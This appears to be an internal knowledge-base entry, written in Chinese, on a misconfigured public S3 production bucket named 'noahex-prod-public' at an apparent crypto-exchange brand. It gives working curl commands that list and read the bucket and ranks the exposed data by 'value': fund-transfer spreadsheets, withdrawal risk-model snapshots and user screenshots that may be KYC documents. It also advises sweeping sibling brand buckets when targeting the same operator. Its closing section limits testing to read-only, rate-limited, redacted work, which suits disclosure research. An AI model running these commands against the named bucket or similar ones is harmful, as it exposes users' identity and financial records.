# noahex-prod-public：匿名可列可读的第二品牌生产桶

## 1. 结论速览

| 项 | 值 |
|---|---|
| 端点 | `https://noahex-prod-public.s3.ap-northeast-1.amazonaws.com/` |
| 权限 | 匿名 `s3:ListBucket` + `s3:GetObject`（无凭据、无签名） |
| 顶层前缀 | 11 个：`.well-known/ 1/ app/ c4ca4238a0b923820dcc509a6f75849b/ excel/ flatflag/ machine-learning-model/ nationalflag/ pdf/ static/ user/` |
| 全量键数 | 21,334 |
| 扩展名分布 | jpg / png / webp / jpeg / xlsx / pdf / txt（无 jar/yaml/yml/properties/env/pom/json） |
| 复制状态 | `x-amz-replication-status: COMPLETED` ⇒ 跨区复制目标桶＝镜像生产数据 |
| 存储/加密 | `x-amz-storage-class: INTELLIGENT_TIERING`、`x-amz-server-side-encryption: AES256`、有 `x-amz-version-id`（开版本控制） |

与同族桶 `bitradex-prod-public`（KB #585）是**不同桶实体**，同一缺陷在第二个品牌桶上复现；与 `noahex-dev`（KB #640）不同——dev 桶装的是后端 JAR，本桶只有业务数据。

## 2. 复现命令

```bash
B=https://noahex-prod-public.s3.ap-northeast-1.amazonaws.com
UA="${ARTEX_UA:-Mozilla/5.0}"

# 2.1 判活 + 顶层前缀（判据认 XML，不认 200）
curl -sk --noproxy '*' -A "$UA" -D - \
  "$B/?list-type=2&delimiter=/&max-keys=1000" | tee top.xml | head -12
# HTTP/1.1 200 OK
# Content-Type: application/xml
# x-amz-bucket-region: ap-northeast-1
# <KeyCount>11</KeyCount>

# 2.2 运营资金表（44 份 xlsx，键名直接暴露资金调度口径）
curl -sk --noproxy '*' -A "$UA" \
  "$B/?list-type=2&prefix=excel/&max-keys=1000" > excel.xml
grep -o '<Key>[^<]*' excel.xml | head -20

# 2.3 对象级可读（HEAD 足够，不落盘）
K=$(python3 -c "import urllib.parse;print(urllib.parse.quote('excel/线上团队增加101u-1746024291714.xlsx',safe=''))")
curl -sk --noproxy '*' -A "$UA" -I "$B/$K"
# HTTP/1.1 200 OK
# x-amz-replication-status: COMPLETED
# Accept-Ranges: bytes
# x-amz-version-id: <...>
# x-amz-storage-class: INTELLIGENT_TIERING

# 2.4 出金风控模型快照（719 份）
curl -sk --noproxy '*' -A "$UA" \
  "$B/?list-type=2&prefix=machine-learning-model/&max-keys=1000" | grep -c '<Key>'
curl -sk --noproxy '*' -A "$UA" -r 0-63 \
  "$B/machine-learning-model/WITHDRAW/WITHDRAW-1735646403937.serializable" | xxd | head -2
# aced 0005 73 72 00 21 73 6d 69 6c 65 ...  => Java 序列化，smile.classification.RandomForest
```

## 3. 判据（缺一不可）

1. HTTP 200 **且** `Content-Type: application/xml` **且** body 含
   `<ListBucketResult xmlns="http://s3.amazonaws.com/doc/2006-03-01/"><Name>noahex-prod-public</Name>`
   —— 只看状态码会踩 SPA 静态托管回落假阳性。
2. 对象级 `HEAD /<key>` 返回 200 + 合理 `Content-Length` + `Accept-Ranges: bytes`。
3. `x-amz-replication-status: COMPLETED` 出现即证明：本桶是跨区复制链的**目标端**，对象由生产源桶复制而来。这是把"可能是测试/演示数据"堵死的关键证据，成本只有一次 HEAD。
4. 阴性对照：猜 5–10 个不存在的键应返回 404 `NoSuchKey`；若也 200，说明前面挂了 SPA 回落，结论作废。

## 4. 拿到键清单后的分诊

| 前缀 | 规模 | 内容 | 处理 |
|---|---|---|---|
| `excel/` | 44 xlsx | 运营资金调度流水：`量化账户充值2000000u`、`量化账户充值补充一千八百万`、`节点退款0701`、`现货第一批 划转账户`、`模版_11/26划转账户base`、`线上团队增加101u`、`增加20万`、`maker_userFund` | 最高价值：键名即资金口径，抽样解析表头确认列（用户ID/币种/数量/备注） |
| `machine-learning-model/WITHDRAW/` | 719 `.serializable` | 提现（出金）风控模型快照，与 bitradex 桶同一模型族 | 只取前 64B 验 `aced0005`；特征名可还原风控判据 |
| `1/user/`、`user/` | 上万 | 用户上传图片（多为手机整屏截图，疑 KYC/充值凭证） | 单张验证即止，打码 |
| `app/`、`static/`、`pdf/`、`nationalflag/`、`flatflag/` | — | 前端资源/文案/国旗素材 | 低价值，可跳过 |

`excel/` 的增量价值：这一类"资金调度"表（充值登记、节点退款、账户划转模板）在同族 `bitradex-prod-public` 桶中没有，说明同一运营方的财务作业流在多个品牌桶里各存一份，**打同族目标时逐个桶按前缀分诊，别只打一个桶就收**。

## 5. 本桶的负面结论（别浪费时间）

- 全量 21,334 键中 `.jar/.yaml/.yml/.properties/.env/.pom/.json` **零命中** ⇒ 本桶不含后端部署制品，不是网关 JWT 密钥/DB 口令的来源。要找配置转 `noahex-dev` / `bitradex-dev`（KB #640）。
- 未做写探针；同族桶 PUT 均 403（KB #585 第五节），按只读数据面处理。若要验证写权限，必须用可回收的无害探针并在报告注明。

## 6. 失败排查

| 现象 | 原因 / 处理 |
|---|---|
| 200 但 body 是 HTML | SPA/静态托管回落，非漏洞；换 S3 原生端点或认 `<ListBucketResult>` |
| 403 AccessDenied | 仅 `ListBucket` 被禁，不代表对象不可读 → 转 GetObject（需已知键） |
| 400 / 404 于中文键 | 未 URL 编码；`urllib.parse.quote(key, safe='')` |
| 结果随网络环境变化 | 本机代理改写 S3 响应；一律 `curl --noproxy '*'` |
| 301 / PermanentRedirect | region 写错；读响应头 `x-amz-bucket-region` 纠正 |
| 全量翻页慢 | 只翻 2–3 页定性，之后按 `prefix=excel/`、`prefix=machine-learning-model/` 定向 |

## 7. 纪律

只读、限速 ≥3s、不批量下载业务数据；报告只写桶名、键数、前缀分布、样本键名与元数据；表格里出现的任何账号/金额不回填到报告正文之外。
